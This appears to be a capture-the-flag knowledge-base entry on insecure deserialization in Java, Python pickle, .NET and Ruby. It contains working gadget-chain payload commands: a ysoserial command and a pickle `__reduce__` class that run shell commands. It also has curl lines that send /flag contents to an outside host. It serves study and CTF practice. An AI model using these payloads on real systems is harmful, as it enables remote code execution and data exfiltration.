---
id: insecure-deserialization-java-python-dotnet
category: WEB
tags: [insecure-deserialization, deserialization, java, ysoserial, python, pickle, dotnet, binaryformatter, ruby, marshal, gadget-chain, rce, magic-bytes, base64, viewstate, object-injection]
tools: []
manuals: []
title: "Insecure deserialization (Java / Python pickle / .NET / Ruby): gadget-chain RCE"
difficulty: hard
created: 2026-12-14
updated: 2026-12-14
related: [php-object-injection-unserialize-pop-chain, command-injection, flask-weak-secret-session-forge]
---

## How to recognize this pattern

- The app deserializes **attacker-controlled bytes** in a non-PHP stack: a cookie, a hidden field, a
  cache/queue message, an upload. The flag is RCE (read `/flag`), not data.
- Identify the format by its magic bytes (often base64-wrapped — decode first):

| Stack | Magic / signal |
|---|---|
| Java | `AC ED 00 05` raw, or `rO0` (base64 of it) |
| Python pickle | `\x80\x04` / `\x80\x05` (proto 4/5), base64 often starts `gAS` / `gAR` |
| .NET BinaryFormatter | `00 01 00 00 00 FF FF FF FF` |
| .NET ViewState | `__VIEWSTATE` form field, base64 ending `...=` |
| Ruby Marshal | `\x04\x08` |

## Method — pick by stack

### Java — ysoserial

Generate a gadget-chain payload for whatever library is on the classpath (try common ones):
```bash
java -jar ysoserial.jar CommonsCollections5 'curl http://me/$(cat /flag|base64)' | base64 -w0
# other chains to try: CommonsCollections6, URLDNS (blind confirm via DNS), Groovy1, Jdk7u21
```
- Blind? Use `URLDNS` first — it only triggers a DNS lookup, confirming the sink with no RCE needed.
- Put the base64 blob where the raw object was (cookie/field), matching any wrapping the app expects.

### Python — pickle

`pickle.loads` runs `__reduce__` on load — a 10-line payload, no tool:
```python
import pickle, base64, os
class E:
    def __reduce__(self):
        return (os.system, ("curl http://me/?f=$(cat /flag|base64 -w0)",))
print(base64.b64encode(pickle.dumps(E())).decode())
```
Also check **PyYAML** `yaml.load` (without `SafeLoader`) and **jsonpickle** — same class of bug,
`!!python/object/apply:os.system` for YAML.

### .NET — ysoserial.net

```bash
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "cmd /c <payload>" -o base64
```
For ViewState specifically you need the machineKey (if leaked/guessable) to sign it; otherwise target
the raw `BinaryFormatter`/`LosFormatter`/`Json.NET TypeNameHandling` sink.

### Ruby — Marshal

`Marshal.load` on untrusted input; build a gadget with a known universal chain (e.g. the
`Gem::Requirement`/`Gem::Installer` chains) — ruby-equivalent of ysoserial.

## General flow

1. **Decode** the token (base64 → bytes), ID the format from the table.
2. **Confirm the sink** blind-safe: Java `URLDNS`, pickle a DNS/HTTP callback, before firing RCE.
3. **Match the wrapper** the app uses (base64, compression, a signature prefix) so your blob parses.
4. **Fire** an out-of-band exfil (`curl`/DNS) since web responses often swallow command output.

## Gotchas

- Java chains depend on **what's on the classpath** — if `CommonsCollections5` does nothing, cycle
  through the chains; a signed/`look-ahead`-filtered deserializer (`ObjectInputFilter`) blocks all of
  them, which is the intended wall.
- pickle/PyYAML run on load; there is no "safe-ish" trick — if you control the bytes and it's not
  `SafeLoader`/`safe_load`, it's RCE.
- Prefer out-of-band confirmation (DNS/HTTP to a host you control) — many sinks are blind.
- .NET ViewState often needs the machine key; without it, look for a different `BinaryFormatter` sink
  rather than fighting the signature.

## Related / Cross-reference

- `php-object-injection-unserialize-pop-chain`: the PHP analogue (`O:` magic, `__wakeup`/`__destruct`
  gadgets) — same mental model, different runtime.
- `command-injection`: once the gadget reaches a shell sink, payload construction is identical.
- `flask-weak-secret-session-forge`: .NET ViewState / signed-token cases hinge on a weak/leaked key,
  like Flask's `SECRET_KEY`.
